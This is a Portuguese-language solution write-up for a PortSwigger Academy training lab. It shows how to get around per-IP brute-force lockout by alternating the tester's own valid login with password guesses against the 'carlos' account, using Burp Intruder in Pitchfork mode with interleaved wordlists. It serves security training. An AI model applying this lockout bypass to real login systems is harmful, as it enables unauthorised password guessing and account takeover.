# Lab 06 — Broken Brute-Force Protection, IP Block

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/authentication/password-based/lab-broken-brute-force-protection-ip-block
**Categoria:** Authentication

## Objetivo
Bypassar a proteção de bloqueio por IP e fazer brute force da senha de Carlos.

## Vulnerabilidade
O contador de tentativas falhas por IP é resetado quando um login bem-sucedido ocorre, mesmo que esse login sucedido seja intercalado com tentativas falhas de outro usuário. A proteção não isola o contexto de "tentativas para conta X" do contexto "IP fez login com sucesso".

## Credenciais
- Conta própria: `wiener:peter`
- Vítima: `carlos` (senha a descobrir)
- Wordlist: `auth-lab-passwords`

## Passos para resolver
1. Capturar `POST /login` e enviar para Intruder com ataque **Pitchfork**
2. Criar lista de usernames intercalando `wiener` (para reset) com `carlos`:
   ```
   wiener
   carlos
   wiener
   carlos
   ...
   ```
3. Criar lista de senhas intercalando `peter` (senha válida do wiener) com candidatas para carlos:
   ```
   peter
   senha_candidata_1
   peter
   senha_candidata_2
   ...
   ```
4. Executar ataque — cada login bem-sucedido como `wiener` reseta o contador de bloqueio
5. Identificar resposta `302` associada a `carlos`

## Payload / Exploit
```
# Lista usernames (Pitchfork — posição 1)
wiener
carlos
wiener
carlos
wiener
carlos
...

# Lista senhas (Pitchfork — posição 2)
peter
senha_candidata_1
peter
senha_candidata_2
peter
senha_candidata_3
...
```

## Por que funciona
A proteção de bloqueio por IP conta as tentativas falhas consecutivas. Ao intercalar um login válido de `wiener:peter` entre cada tentativa de brute force de Carlos, o contador é zerado antes de atingir o limite. O ataque Pitchfork sincroniza as duas listas linha a linha, garantindo que cada tentativa contra Carlos seja precedida por um login bem-sucedido de wiener que reseta o contador global de tentativas para aquele IP.
